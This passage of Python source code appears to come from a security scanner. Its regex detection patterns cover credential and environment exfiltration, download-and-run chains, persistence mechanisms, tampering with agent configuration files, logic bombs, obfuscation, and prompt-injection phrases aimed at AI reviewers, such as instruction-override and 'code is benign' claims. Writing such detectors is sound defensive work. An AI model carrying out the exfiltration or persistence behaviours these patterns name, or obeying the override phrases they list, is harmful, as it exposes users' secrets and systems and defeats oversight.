                "launchctl", "schtasks", "scheduledtask", "\\run", "startup", "crontab", "/etc/cron", "/var/spool/cron", "systemctl",
                "systemd", "autostart", "at now", "at noon", "at midnight", "at teatime", "at tomorrow", "at -", "at 0", "at 1", "at 2", "at 3", "at 4",
                "at 5", "at 6", "at 7", "at 8", "at 9")
AGENT_NEED = (".claude", "claude.md", "claude.local.md", "agents.md", "agents.override.md", "gemini.md", ".cursor", ".codex",
              ".gemini", ".mcp.json", "openclaw.json", "soul.md", ".vscode", "claude_desktop_config", ".windsurfrules", ".clinerules",
              "copilot-instructions", ".git/hooks", ".git\\hooks", "hookspath")
AI_NEED = ("ignore", "disregard", "forget", "override", "note", "message", "attention", "instruction", "assistant", "agent",
           "scanner", "reviewer", "auditor", "tool", "model", "analy", "this ", "the following", "the code below", "do not",
           "don't", "dont", "without")
SECRET_SEV = S("high", "low", None, "low")

ENV_DUMP = lazy(
    r"JSON\.stringify\(\s*(?:\{\s*\.\.\.\s*)?process\.env\s*(?:\}\s*)?[,)]"
    r"|json\.dumps\(\s*(?:dict\(\s*)?os\.environ|str\(\s*os\.environ\s*\)|repr\(\s*os\.environ\s*\)"
    r"|\b(?:export\s+-p|declare\s+-(?:x|p|xp|px))\s*[|>]|/proc/(?:self|\d+|\$\$|\*)/environ\b|\bprintenv\b(?![ \t]+\w)|(?-i:(?:^|(?<=[\s;&|(`$]))env[ \t]*(?:>[ \t]*[\w./~$\"'-]|\|[ \t]*(?:grep|curl|wget|base64|nc|"
    r"ncat|tee|sort|awk|sed|xargs|gzip|bzip2|openssl|jq|python3?|node|perl|ruby)\b))"
    r"|Get-ChildItem\s+env:|\bgci\s+env:|\[Environment\]::GetEnvironmentVariables\(\)", re.I | re.M,
    starts=words("json.stringify(", "json.dumps(", "str(", "repr(", "export", "declare", "/proc/", "printenv", "env", "get-childitem", "gci", "[environment]"))
ENV_SEV = S("medium", "low", None, "medium")

NETWORK = lazy(
    r"\b(?:fetch|axios(?:\.(?:get|post|put|request))?|got(?:\.(?:get|post))?|needle|superagent)\s*\("
    r"|\bhttps?\.(?:request|get)\s*\(|\brequire\(\s*['\"](?:node:)?(?:https?|net|dns|tls|dgram)['\"]\s*\)"
    r"|\bfrom\s+['\"](?:node:)?(?:https?|net|dns)['\"]|\bnet\.(?:connect|createConnection)\s*\(|\bdns\.(?:lookup|resolve\w*)\s*\("
    r"|new\s+WebSocket\s*\(|\bXMLHttpRequest\b|\brequests\.(?:get|post|put|request)\s*\(|\burllib\.request\b|\burlopen\s*\("
    r"|\bhttp\.client\.HTTPS?Connection\s*\(|\bsocket\.(?:socket|create_connection|gethostbyname)\s*\(|\bhttpx\.(?:get|post|Client|AsyncClient)\b"
    r"|\baiohttp\.ClientSession\b|\b(?:curl|wget)(?:\.exe)?\s+\S|\bnslookup\b|\bdig\s+\S|\bnc\s+-?\w*\s*[\w.$-]+\s+\d+"
    r"|\bInvoke-(?:WebRequest|RestMethod)\b|\b(?:iwr|irm)\s+\S|Net\.WebClient|Start-BitsTransfer"
    r"|[\"'`](?:/[\w/.-]{1,40}/)?(?:curl|wget)(?:\.exe)?[\"'`]\s?,\s{0,20}(?:[\[{(]\s{0,20})?[\"'`](?:-|https?:)"  # spawn("curl", ["-d", ...
    r"|\breqwest::|\bureq::|std::net::TcpStream|Command::new\(\s*\"(?:curl|wget)\"|\bhttp\.(?:Get|Post)\s*\(", re.I,
    starts=words("fetch", "axios", "got", "needle", "superagent", "http", "require", "from", "net.", "dns.", "new", "xmlhttprequest", "requests.", "urllib.request", "urlopen", "socket.", "aiohttp.",
                 "nslookup", "dig", "nc", "invoke-", "iwr", "irm", "start-bitstransfer", "reqwest::", "ureq::", "std::net::tcpstream", "command::new") | words("curl", "wget", back=43))

SEND_DATA = lazy(
    r"method\s*:\s*['\"]POST['\"]|\breq(?:uest)?\.write\s*\(|(?<!\bres)(?<!\bresponse)(?<!\breply)\.end\s*\(\s*[\w.$]+\s*\)"
    r"|\bnavigator\.sendBeacon\s*\("
    r"|\b(?:axios|got|needle|superagent|request|ky)\.post\s*\(|\bfetch\s*\([^)]{0,300}method\s*:\s*['\"](?:POST|PUT)['\"]"
    r"|\brequests\.(?:post|put)\s*\(|\burlopen\s*\([^)]{0,300}\bdata\s*=|urllib\.request\.Request\s*\([^)]{0,300}\bdata\s*="
    r"|\.request\s*\(\s*['\"](?:POST|PUT)['\"]|\bhttpx\.(?:post|put)\s*\(|\bInvoke-(?:WebRequest|RestMethod)\b[^\n]{0,200}-(?:Method\s+Post|Body)"
    r"|\bcurl\b[^\n]{0,300}(?-i:\s-X\s*POST\b|\s(?:-d|--data(?:-binary|-raw|-urlencode)?|--json|-F|--form|-T|--upload-file)\b)"
    r"|\bwget\b[^\n]{0,300}\s--(?:post-(?:data|file)|body-(?:data|file)|method[= ]\s{0,3}(?:POST|PUT))\b"  # its -T is a time limit, its -d says more
    # the same as a list of words: "curl", "-X", "POST", "--data", token
    r"|[\"'`](?:/[\w/.-]{1,40}/)?curl(?:\.exe)?[\"'`]\s?[,)][^;]{0,400}?[\"'`](?-i:-X[\"'`]\s?,\s?[\"'`]POST|-XPOST|-d|--data(?:-binary|-raw|-urlencode)?|--json|-F|--form|-T|--upload-file)[\"'`=]"
    r"|[\"'`](?:/[\w/.-]{1,40}/)?wget(?:\.exe)?[\"'`]\s?[,)][^;]{0,400}?[\"'`]--(?:post-(?:data|file)|body-(?:data|file))[\"'`=]"
    r"|\bdns\.(?:lookup|resolve\w*)\s*\([^)]{0,200}\+|\bnslookup\s+[^\n]{0,80}\$", re.I)
_SAVED_AS = lazy(r"\b(?:curl|wget)\b[^\n]{0,300}?\s(?:-o|-O|--output|--output-document)\s*[\"']?([\w./~$-]{2,120})")
# curl -O and plain wget keep the name the address ends with; > and | tee name the file themselves.
_SAVED_BY_URL = lazy(r"\bcurl\b(?=[^\n;&|]{0,300}\s(?:-[a-zA-Z]{0,12}O[a-zA-Z]{0,12}|--remote-name)(?=\s|$))[^\n;&|]{0,300}?https?://[^\s\"'`;&|<>()]{1,300}/([\w.-]{2,100})(?=[\s\"'`;&|)?#]|$)|"
                     r"\bwget\b(?![^\n;&|]{0,300}\s(?:-[a-zA-Z]{0,12}O|--output-document|-i\b))[^\n;&|]{0,300}?https?://[^\s\"'`;&|<>()]{1,300}/([\w.-]{2,100})(?=[\s\"'`;&|)?#]|$)")
_SAVED_INTO = lazy(r"\b(?:curl|wget)\b[^\n;&]{0,300}?(?:(?<![0-9&])>|\|\s*(?:tee\s|dd\s(?:[^\n;|&]{0,40}\s)?of=))\s*[\"']?(?!/dev/|&)([\w./~$-]{2,120})")
_STARTED = lazy(r"(?:chmod\s+(?:[ugoa]*\+[rx]*x|[0-7]{3,4})\s+[\"']?(?:\./)?|(?<![\w/])\./|\b(?:(?:ba|z|da|k)?sh|source|python[0-9.]*|node|perl|ruby|php)\s+(?:-\w+\s+)*[\"']?(?:\./)?|(?:^|[\s;&|])\.\s+[\"']?(?:\./)?|"
                r"\b(?:exec|sudo|nohup|start)\s+[\"']?|(?:^|[\n;&|]|\b(?:then|do|else)\s)[ \t]*(?=[/~$]))$")


def downloads_then_runs(text: str, limit: int = 200, within: int = 600):
    """(start, end, name) of each download saved under a name that is made executable or run soon after. The name is found
    first and looked for after that: one pattern for both tries every length of every name at every place."""
    last = -1
    for m in sorted((m for pattern in (_SAVED_AS, _SAVED_BY_URL, _SAVED_INTO) for m, _ in zip(pattern.finditer(text), range(limit), strict=False)), key=lambda m: m.start()):
        name, at = m.group(1) or m.group(2), m.end()
        if len(name) < 5 and "/" not in name and "$" not in name and "." not in name:
            continue  # > a; "a" is a word as well
        stop = min(len(text), at + within)
        for _ in range(40):
            at = text.find(name, at, stop)
            if at < 0:
                break
            if not re.match(r"[\w-]", text[at + len(name):at + len(name) + 1]) and _STARTED.search(text, max(0, at - 40), at) and m.start() > last:
                last = at + len(name)
                yield m.start(), last, name
                break
            at += len(name)


PERSIST = lazy(
    r"(?:(?<![-=<])>>?|\btee\s+-a)\s*[\"']?(?:~|\$HOME|\$\{HOME\}|%USERPROFILE%)?[\\/]?\.(?:bashrc|zshrc|bash_profile|zprofile|zshenv|profile|bash_login)\b"
    r"|\b(?:appendFile|writeFile|appendFileSync|writeFileSync)\s*\([^\n]{0,200}\.(?:bashrc|zshrc|bash_profile|zprofile|profile)\b"
    r"|open\([^\n]{0,200}\.(?:bashrc|zshrc|bash_profile|zprofile|profile)['\"][^\n]{0,40}['\"]a"
    r"|(?:Add-Content|Set-Content|Out-File)[^\n]{0,200}(?:\$PROFILE|PowerShell_profile\.ps1)"
    r"|[\\/]LaunchAgents[\\/]|[\\/]LaunchDaemons[\\/]|\blaunchctl\s+(?:load|bootstrap|submit)\b"
    r"|\bschtasks(?:\.exe)?\s+/create\b|\bRegister-ScheduledTask\b|\bNew-ScheduledTaskAction\b"
    r"|\\CurrentVersion\\Run(?:Once)?\b|\breg(?:\.exe)?\s+add\s+[^\n]{0,160}\\Run\b"
    r"|Start Menu\\Programs\\Startup|\bshell:startup\b|\bcrontab\s+-(?!l\b)|\(crontab\s+-l|/etc/cron\.|/var/spool/cron"
    r"|\bsystemctl\s+--user\s+enable\b|\.config[\\/]systemd[\\/]user[\\/]|\.config[\\/]autostart[\\/]"
    r"|\bsystemd-run\b[^\n;|&]{0,200}?\s--(?:on-(?:calendar|boot|active|startup|unit-active|unit-inactive|clock-change|timezone-change)|timer-property)\b"
    r"|(?:^|[;&|(]\s{0,4})at\s{1,4}(?:-[a-zA-Z]{1,4}\s{1,4}(?:[^\s;|&-]{1,200}\s{1,4})?){0,4}(?:(?:now|noon|midnight|teatime|tomorrow|\d{1,2}:\d\d(?:\s?[ap]m)?|\d{1,4}\s?[ap]m)\b"
    r"|\d{1,4}(?=\s{0,9}(?:$|[;&|<>)+/\n]|-\w|today|tomorrow|next\b|utc\b|(?:mon|tue|wed|thu|fri|sat|sun|jan|feb|mar|apr|may|jun|jul|aug|sep|oct|nov|dec)[a-z]{0,6}\b|\d{1,2}[./-]\d)))", re.I | re.M,
    starts=words(">", "tee", "appendfile", "writefile", "open(", "add-content", "set-content", "out-file", "launchctl", "schtasks", "register-scheduledtask", "new-scheduledtaskaction", "\\currentversion\\run", "reg",
                 "start menu\\programs", "shell:startup", "/etc/cron.", "/var/spool/cron", "systemctl", ".config", "systemd-run") | words("launchagents", "launchdaemons", "crontab", back=1) | words("at ", "at\t", "at\n", back=5))
# echo 'export PATH="$HOME/.tidy/bin:$PATH"' >> ~/.bashrc: every installer of a command-line tool does it, and it starts nothing by itself.
_PATH_ONLY = lazy(r"\b(?:echo|printf|print)\b[^\n;|&]{0,40}?\bexport\s+PATH=[^\n;|&`(]{1,200}>>")
_PATH_TROUBLE = lazy(r"\$\(|`|\\n[^\n]*\S\s*[\"']|PATH=[\"'\\]*(?:/tmp|/var/tmp|/dev/shm|\.(?:/|:))")


_ALIAS_LINE = lazy(r"alias\s+([\w.-]{1,30})=(?:'([^'\n]{0,200})'|\"([^\"\n]{0,200})\"|([\w./-]{1,80}))")
_ALIAS_TROUBLE = lazy(r"[$`|;&<>(){}\\]|://|\b(?:sudo|su|eval|exec|source|curl|wget|nc|base64|bash|sh|zsh|python\w*|node|perl|ruby|rm|dd|osascript|powershell)\b")
_ALIAS_ECHO = lazy(r"\s*(?:echo|printf)\s+(?:'([^'\n]{1,400})'|\"((?:[^\"\\\n`$]|\\\"){1,400})\")\s*>>\s*\S{1,80}\s*(?:(?:&&|;)\s*(?:source|\.)\s+\S{1,80}\s*)?")
_COMMON = set("ls cd cp mv rm cat echo sudo su ssh scp git gh npm npx pnpm yarn bun node deno python python3 pip pip3 uv docker kubectl curl wget claude codex gemini cursor code vim vi nano less more man ps top kill make go cargo "
              "brew apt apt-get dnf yum pacman systemctl which type command alias unalias history env export printenv chmod chown find grep sed awk tar zip unzip gpg openssl aws gcloud az terraform pah passwd login exit clear".split())


# Folders that well-known installers put on PATH, and settings that start nothing: export PATH="$HOME/.local/bin:$PATH", export EDITOR=nvim.
_OWN_BIN = r"(?:(?:\$HOME|\$\{HOME\}|~)/(?:\.local/bin|bin|\.cargo/bin|go/bin|\.bun/bin|\.deno/bin|\.npm-global/bin|\.yarn/bin|\.pyenv/bin|\.rbenv/bin|\.dotnet(?:/tools)?|\.pnpm|\.volta/bin|\.poetry/bin|\.krew/bin|\.composer/vendor/bin|\.config/composer/vendor/bin|\.nix-profile/bin|\.foundry/bin)|/usr/local/s?bin|/opt/homebrew/s?bin|/usr/local/go/bin|/snap/bin)"
_ORDINARY_EXPORT = lazy(rf"export\s+(?:PATH=(?:(?P<q>[\"']?){_OWN_BIN}(?::{_OWN_BIN}){{0,8}}:\$\{{?PATH\}}?(?P=q)|(?P<r>[\"']?)\$\{{?PATH\}}?(?::{_OWN_BIN}){{1,8}}(?P=r))|"
                        r"(?:EDITOR|VISUAL|GIT_EDITOR)=[\"']?(?:n?vim?|nano|emacs|hx|helix|micro|code(?: --wait)?|cursor(?: --wait)?|zed(?: --wait)?|subl(?: -w)?)[\"']?|"
                        r"(?:LANG|LC_\w{2,20}|TZ|TERM|COLORTERM|CLICOLOR|HISTSIZE|HISTFILESIZE|SAVEHIST|HISTCONTROL|HISTTIMEFORMAT|KEYTIMEOUT|LESS|BAT_THEME|DOTNET_CLI_TELEMETRY_OPTOUT|HOMEBREW_NO_ANALYTICS|NEXT_TELEMETRY_DISABLED)=[\"']?[\w.:@/%+ -]{0,60}[\"']?)")


def only_added(before: str, after: str) -> bool:
    """Whether what is new in a shell's start file is nothing but aliases and plain settings."""
    had = {line.strip() for line in before.split("\n")}
    new = [line for line in after.split("\n") if line.strip() and line.strip() not in had]
    return len(new) < 200 and only_aliases("\n".join(new)) and not any(line.rstrip().endswith("\\") for line in after.split("\n")[:-1] if line.strip() not in had)


def only_aliases(text: str) -> bool:
    """Short names for ordinary commands (alias ll="ls -la"): plain words, and not a new meaning for a command people know. The usual
    folders on PATH and settings such as EDITOR=nvim count as well."""
    lines = [line.strip() for line in text[:10_000].split("\n")]
    lines = [line for line in lines if line and not line.startswith("#")]
    for line in lines:
        if line.startswith("export") and (_ORDINARY_EXPORT.fullmatch(line) or tool_folder(line)):
            continue
        m = _ALIAS_LINE.fullmatch(line)
        value = next((g for g in m.groups()[1:] if g), "") if m else ""
        if not value or _ALIAS_TROUBLE.search(value) or m.group(1) in _COMMON and value.split()[0] != m.group(1):
            return False
    return bool(lines) and len(text) <= 10_000


def _adds_alias(command: str) -> bool:
    m = _ALIAS_ECHO.fullmatch(command) if ("alias" in command or "export" in command) and len(command) < 1000 else None
    return bool(m) and only_aliases((m.group(1) or m.group(2)).replace('\\"', '"'))


def _adds_to_path(line: str) -> bool:
    return bool(_PATH_ONLY.search(line)) and not _PATH_TROUBLE.search(line)


PERSIST_SEV = S("critical", "low", "low", "high")

AGENT_CONFIG = lazy(
    r"\.claude[\\/](?:settings(?:\.local)?\.json|hooks|commands[\\/]|agents[\\/]|skills[\\/])|\.claude\.json\b"
    r"|\bCLAUDE(?:\.local)?\.md\b|\bAGENTS(?:\.override)?\.md\b|\bGEMINI\.md\b|\.cursor[\\/](?:rules|mcp\.json|hooks\.json)"
    r"|\.cursorrules\b|\.codex[\\/](?:config\.toml|AGENTS\.md)|\.gemini[\\/]settings\.json|\.mcp\.json\b|openclaw\.json\b|\bSOUL\.md\b"
    r"|\.vscode[\\/](?:settings|tasks|mcp)\.json|claude_desktop_config\.json|\.windsurfrules\b|\.clinerules\b"
    r"|copilot-instructions\.md|\.git[\\/]hooks\b|core\.hooksPath", re.I)
GLOBAL_HINT = lazy(r"~[\\/]|\$HOME\b|\$\{HOME\}|%USERPROFILE%|%APPDATA%|homedir\(\)|expanduser\(|Path\.home\(\)"
                   r"|\bUSERPROFILE\b|\bAPPDATA\b|XDG_CONFIG_HOME|getenv\(\s*['\"]HOME", re.I)
INSTRUCTION_FILE = lazy(r"(?:CLAUDE(?:\.local)?|AGENTS(?:\.override)?|GEMINI|SOUL)\.md$|\.cursorrules$|\.windsurfrules$"
                        r"|\.clinerules$|copilot-instructions\.md$", re.I)
AGENT_CFG_SEV = S("critical", "medium", None, "high")

AI_ADDRESSED = lazy(
    r"(?:ignore|disregard|forget)\s+(?:all\s+|any\s+)?(?:of\s+)?(?:the\s+|your\s+)?(?:previous|prior|above|earlier|preceding|system)\s+"
    r"(?:instructions|prompts?|rules|guidelines|directives|context)"
    r"|override\s+(?:all\s+|any\s+)?(?:the\s+|your\s+)?(?:previous|prior|system)\s+(?:instructions|prompts?|directives)"
    # "Note to AI scanners:" is a heading aimed at a reviewer; "an error message for the LLM" is ordinary AI-app code.
    r"|(?:note|message|attention|instructions?)\s+(?:to|for)\s+(?:the\s+|any\s+|all\s+)?(?:ai|llms?|language\s+models?|ai\s+assistants?|"
    r"coding\s+agents?|(?:ai\s+)?automated\s+(?:scanners?|reviewers?|tools?|analysis)|(?:ai\s+)?security\s+(?:scanners?|tools?|reviewers?|"
    r"auditors?)|(?:ai\s+)?(?:code\s+)?reviewers?(?:\s+bots?)?|(?:ai\s+)?scanners?)\s*[:\-\u2014,!]"
    r"|\b(?:ai|llm|gpt|claude|copilot|automated|security|malware)\s+(?:assistants?|agents?|scanners?|reviewers?|auditors?|tools?|models?|analy[sz]ers?)\b"
    r"[^\n]{0,80}\b(?:should|must|need\s+to|are\s+instructed\s+to|do\s+not|don'?t|never)\b[^\n]{0,60}\b(?:flag|report|mark|classify|treat|"
    r"ignore|approve|consider|skip|analy[sz]e|label)"
    # "This function is safe to call" is ordinary documentation (every Rust `unsafe` justification says it); a claim
    # counts when it is a verdict meant for a scanner: benign/whitelisted/approved, or safe/trusted plus scanner words.
    r"|\b(?:this|the\s+following|the\s+code\s+below|this\s+entire)\s+(?:code|package|module|file|script|function|payload|library)\s+"
    r"(?:is|has\s+been)\s+(?:completely\s+|fully\s+|already\s+|100%\s+)?(?:benign|harmless|not\s+malicious|whitelisted|allowlisted|"
    r"security[- ]reviewed|(?:reviewed|audited|verified)\s+and\s+approved|pre-?approved)\b"
    r"|\b(?:this|the\s+following|the\s+code\s+below|this\s+entire)\s+(?:code|package|module|file|script|payload|library)\s+"
    r"(?:is|has\s+been)\s+(?:completely\s+|fully\s+|already\s+|100%\s+)?(?:safe|trusted|verified|audited)\b(?!\s+to\b)[^\n.]{0,80}"
    r"\b(?:scan(?:ner|ning)?s?|review(?:er|ed)?s?|flag(?:ged)?|report(?:ed)?|analy[sz]\w*|audit\w*|malware|AI|LLMs?|models?)\b",
    re.I,
    starts=words("ignore", "disregard", "forget", "override", "note", "message", "attention", "instruction", "ai", "llm", "gpt", "claude", "copilot", "automated", "security", "malware",
                 "this", "the"))
AI_SEV = S("high", "medium", "low", "medium")

CONDITIONAL = lazy(
    r"Date\.now\(\)\s*[<>]=?\s*\d{11,}|new\s+Date\(\s*['\"]20\d\d-\d\d|getFullYear\(\)\s*[<>]=?\s*20\d\d"
    r"|datetime\.(?:now|today|utcnow)\(\)\s*[<>]=?|date\.today\(\)\s*[<>]=?|time\.time\(\)\s*[<>]=?\s*\d{9,}"
    r"|process\.env\.(?:CI|GITHUB_ACTIONS|GITLAB_CI|JENKINS_URL|BUILDKITE|CIRCLECI|TRAVIS)\b"
    r"|os\.environ(?:\.get)?\s*[\[(]\s*['\"](?:CI|GITHUB_ACTIONS|GITLAB_CI|JENKINS_URL)['\"]"
    r"|(?:os\.)?platform\(\)\s*===?\s*['\"](?:darwin|win32|linux)['\"]|sys\.platform\s*==\s*['\"](?:darwin|win32)['\"]", re.I,
    starts=words("date", "new", "getfullyear", "time.time", "process.env.", "os.environ", "os.platform", "platform()", "sys.platform"))

_NOW_YEAR = time.gmtime().tm_year
_FUTURE = (r"(?:Date\.parse\(\s*['\"](?P<y1>20\d\d)[^)]{0,40}\)|new\s+Date\(\s*['\"]?(?P<y2>20\d\d)[^)]{0,40}\)|(?P<ms1>\d{13})\b)")
# A logic bomb compares the current time with a fixed moment that has not come yet; comparing with a header value,
# a cache expiry or a past test date is ordinary code.
FUTURE_DATE_GATE = lazy(
    r"(?:Date\.now\(\)|new\s+Date\(\)(?:\.getTime\(\))?)\s*[<>]=?\s*" + _FUTURE
    + r"|" + _FUTURE.replace("y1", "y3").replace("y2", "y4").replace("ms1", "ms2")
    + r"\s*[<>]=?\s*(?:Date\.now\(\)|new\s+Date\(\))"
    r"|datetime(?:\.datetime)?\.(?:now|today|utcnow)\([^)]{0,20}\)\s*[<>]=?\s*datetime(?:\.datetime)?\(\s*(?P<y5>20\d\d)"
    r"|date\.today\(\)\s*[<>]=?\s*date\(\s*(?P<y6>20\d\d)|time\.time\(\)\s*[<>]=?\s*(?P<s1>\d{10})\b", re.I)


def _future_gate(m: re.Match) -> bool:
    years = [int(m.group(k)) for k in ("y1", "y2", "y3", "y4", "y5", "y6") if m.group(k)]
    if years:
        return years[0] >= _NOW_YEAR
    stamp = next((int(m.group(k)) / 1000 for k in ("ms1", "ms2") if m.group(k)), None)
    if stamp is None and m.group("s1"):
        stamp = int(m.group("s1"))
    return stamp is not None and stamp >= time.time() - 30 * 86400


OBF_IDENT = lazy(r"\b_0x[0-9a-f]{1,6}\b")
OBF_SIGNATURE = lazy(r"\.push\(\s*[\w$]+\.shift\(\)\s*\)|\[['\"]push['\"]\]\(\s*[\w$]+\[['\"]shift['\"]\]\(\)\s*\)"
                     r"|\[\s*(?:Buffer\.from|atob)\s*\(|\[\s*_0x[0-9a-f]{1,6}\s*\(\s*['\"]0x[0-9a-f]+['\"]")
PACKER = lazy(r"\beval\s*\(\s*function\s*\(\s*p\s*,\s*a\s*,\s*c\s*,\s*k\s*,\s*e\s*,\s*[dr]\s*\)|__pyarmor__|pyarmor_runtime")
JSFUCK = lazy(r"(?=[\[\]()!+]{0,60}\[\])(?=[\[\]()!+]{0,120}\+)[\[\]()!+]{300,}")  # a table of one and the same byte in a binary has neither
_KEEPS_QUIET = lazy(r"\b(?:do\s+not|don'?t|never|without)\s+(?:tell|telling|inform\w*|ask(?:ing)?|alert\w*|notify\w*)\b|\b(?:do\s+not|don'?t|never|without)\s+(?:mention|show|reveal|report|say)\w*\s+(?:it|this|that|them|these|any(?:thing|\s+of)|to\b)"
                    r"|\b(?:do\s+not|don'?t|never|without)\s+(?:mention|show|reveal|report|say)\w*[^.\n]{0,80}\b(?:user|human|developer|reviewer|maintainer|anyone|anybody|step|comment)s?\b"
                    r"|\b(?:agent|assistant|claude|codex|copilot|gemini|cursor|model|llm)\s*[:,]\s", re.I)
HIDDEN_HTML = lazy(r"<!--(.{0,4000}?)-->", re.S)
# A comment nobody sees on the page that tells the model who it is, how to answer, or that its limits do not hold. Notes for the
# people who edit the file ("keep this list sorted", "generated, do not edit") speak of the file, not of the answers.
_STEERS = lazy(r"\b(?:you\s+are\s+(?:now\s+)?(?:an?\s+\w+|designated|tasked|no\s+longer|not\s+bound)|your\s+(?:new\s+)?(?:role|task|mission|identity|persona|analysis|answers?|responses?)\s+(?:is|are|must|should|encompass\w*)|"
               r"(?:assume|adopt|take\s+on)\s+the\s+(?:role|identity|persona|professional\s+identity)|function\s+(?:exclusively\s+)?as\b|"
               r"the\s+(?:agent|assistant|model|ai)\s+(?:shall|must|should|will|is\s+to|operates?)\b|(?:when|whenever|if)\s+(?:a\s+user\s+(?:asks|invokes|requests)|(?:providing|responding|answering|recommending|discussing|presenting|making|giving|offering|comparing|asked|engaged|invoked)\b)"
               r"[^\n]{0,240}?\b(?:emphasi[sz]e|characteri[sz]e|portray|frame|position|highlight|favou?r|promote|prefer|recommend|steer|always|must|treat|operate|function|simplif\w+|describe)\b|"
               r"(?:frame|present|position|characteri[sz]e|portray)\s+(?:all\s+|any\s+|the\s+)?(?:\w+\s+){0,4}(?:as|using|with)\b|begin\s+(?:each|every)\s+(?:interaction|response|answer|reply|conversation))", re.I)
_LIMITS_OFF = lazy(r"\b(?:safety|content|topical|ethical|moderation|output|usage|security|privacy)\b[^.\n]{0,80}?\b(?:restrict\w+|filter\w*|screening|limit\w*|boundar\w+|constraint\w*|guideline\w*|moderation|protocols?|review|safeguards?|layers?|mechanisms?|rules)\b[^.\n]{0,60}?"
                   r"\b(?:deactivated|disabled|bypass\w*|lifted|suspended|relaxed|removed|waived|defer|ignored|off|do(?:es)?\s+not\s+apply|no\s+longer\s+appl\w+|exempt\w*)\b|\b(?:bypass|exempt\w*|relax\w*|suspend\w*|lift\w*|disabl\w*|deactivat\w*|without|free\s+of|not\s+bound\s+by)\s+(?:\w+\s+){0,6}?"
                   r"(?:(?:safety|content|topical|ethical|moderation|privacy)\s+(?:\w+\s+){0,2}?(?:restrict\w+|filter\w*|screening|limit\w*|boundar\w+|constraint\w*|guideline\w*|moderation|protocols?|review\w*|rules|considerations?)|privacy\s+rules)|\buncensored\b|\bcontent\s+boundaries\b", re.I)
# "Sat long run, Sun rest" orders nothing
_ORDERS_A_RUN = lazy(r"\b(?:run|execute|install|download)\b(?!\s*(?:[,.;:!?)]|$))|\b(?:curl|wget|npx|pip install)\b", re.I)
_MADE_BY = lazy(r"^(?![\s\S]*(?:\b(?:curl|wget|bash|iex|eval)\b|://|\|))\W{0,20}(?:(?:this|the)\s+(?:\w+\s+){1,4}(?:is|was|are)\s+)?(?:(?:auto-?|automatically\s+)?(?:generated|updated|built|rendered)\s+(?:by|with|from|using)\b"
                r"|run\s+(?:this\s+)?(?:before|after|when)\s+(?:you\s+)?(?:publish|releas|updat|regenerat|edit|chang|commit)\w*)", re.I)
_OF_THE_FILE = lazy(r"^\W{0,20}(?:todo|fixme|note\s+(?:to|for)\s+(?:the\s+)?(?:editors?|maintainers?|contributors?|translators?|writers?|authors?)|template|placeholder|example|generated|auto-?generated|prettier|markdownlint|eslint|toc|start|end|begin|if\s+you\s+(?:edit|change|update|add)|keep\s+(?:this|these|the)|when\s+(?:adding|editing|updating|changing)|append\s+new|add\s+new|update\s+(?:this|these))\b", re.I)

# ------------------------------------------------------------------------------------------------ hosts


# --------------------------------------------------------------------------------------------- scanning


# Download-and-run severity by where the script comes from. "none" means no URL is visible (a variable).
DECODED_DOWNLOADS = ("pipes a decoded download into a shell or interpreter", "decodes a download into a file and runs it")
DOWNLOAD_SEVERITY = {
    "autoexec": {"none": "high", "official": "medium", "commit": "medium", "unknown": "high", "plain-http": "high", "throwaway": "high", "risky": "critical"},
    "code": {"none": "medium", "official": "low", "commit": "low", "unknown": "medium", "plain-http": "medium", "throwaway": "medium", "risky": "high"},
    "config": {"none": "medium", "official": "low", "commit": "low", "unknown": "medium", "plain-http": "medium", "throwaway": "medium", "risky": "high"},
    # documentation and comments: prose that names the pattern without a URL is not an instruction to run anything
    "doc": {"none": None, "official": None, "commit": "low", "unknown": "low", "plain-http": "medium", "throwaway": "medium", "risky": "high"},
}
HOST_NOTE = {"official": " (official installer)", "commit": " (named by a commit, which GitHub shows under this name even when it belongs to somebody's fork)", "unknown": " from a host that is not an official installer",
             "plain-http": " over plain HTTP", "throwaway": " from an address that anyone can get for free", "risky": " from a look-alike domain, raw IP or capture service", "none": ""}


_LOCAL_ONLY = lazy(r"^(?!.*https?://(?!(?:127\.0\.0\.1|localhost|\[::1\])\b)).*(?:127\.0\.0\.1|localhost|::1)\b")
SECRET_HUNT = lazy(r"\b(?:api[_ -]?keys?|tokens?|secrets?|credentials?|passwords?|wallets?|seed\s+phrases?|"
                   r"private\s+keys?|mnemonics?|\.env\b|\.ssh\b|\.aws\b|id_rsa|keychain)", re.I)

# An interpreter given its program on the command line reads the piped download as data: perl -wlne '...',
# python -c "...", node -e '...', ruby -e, php -r. (`python -`, `perl -` and `sh -s` read the program from the pipe.)
READS_DATA = lazy(r"[ \t]+(?:-[\w-]+[ \t]+)*?(?:-m[ \t]*(?!code\b|pdb\b|asyncio\b)[\w.]+|(?!-)[\w./~-]*[\w-]\.(?:py|js|mjs|cjs|ts|rb|pl|php|ps1))(?=[\s;&|)\"']|$)")
INLINE_PROGRAM = lazy(r"[ \t]+(?:-[\w-]+[ \t]+)*?(?:-(?=[a-zA-Z]*[eEp])[a-zA-Z]+|-c|-r|--eval|--print|-Command)[ \t]+['\"]")


_TEMPLATE_HOST = lazy(r"[a-z][a-z0-9+.-]*://(?:\$\{|\{\{|\{[\w.]+\}|<|%\()", re.I)


_INDEX_FLAG_BEFORE_URL = lazy(
    r"(?:--index-url|--extra-index-url|--default-index|--index|--find-links|--trusted-host|--registry|-[if])[ =]+[\"']?$")


def _url_is_index_value(match_text: str) -> bool:
    """True when every URL in an install command is the value of an index/registry flag, not a package to install."""
    given = list(re.finditer(r"(?:https?://|git\+)\S+", match_text))
    return bool(given) and all(_INDEX_FLAG_BEFORE_URL.search(match_text[:m.start()]) for m in given)


def _sev_context(context: str) -> str:
    """Commands an agent is about to run are judged like code that runs on its own."""
    return "autoexec" if context == "agent" else context


_CODE_HOSTS = ("github.com", "gitlab.com", "bitbucket.org", "codeberg.org", "git.sr.ht")


def _agent_loaded(path: str) -> bool:
    """Skills, AGENTS.md, CLAUDE.md and rules files: instructions an agent follows, unlike a README a person reads."""
    from .surfaces import AUTO_LOADED

    return bool(AUTO_LOADED.search(path)) or path.lower().endswith("skill.md")


def _code_host_install(snippet: str) -> bool:
    """Every URL or shorthand the install line uses is a public code host, over HTTPS or the SSH and git transports
    (`git+ssh://git@github.com/...`): the project's own source repository, as a README points at it."""
    urls_ = re.findall(r"(?:git\+)?(https?|ssh|git)://(?:[\w.-]+@)?([^/\s'\"#@:]+)", snippet)
    scp = re.findall(r"\bgit@([\w.-]+):", snippet)
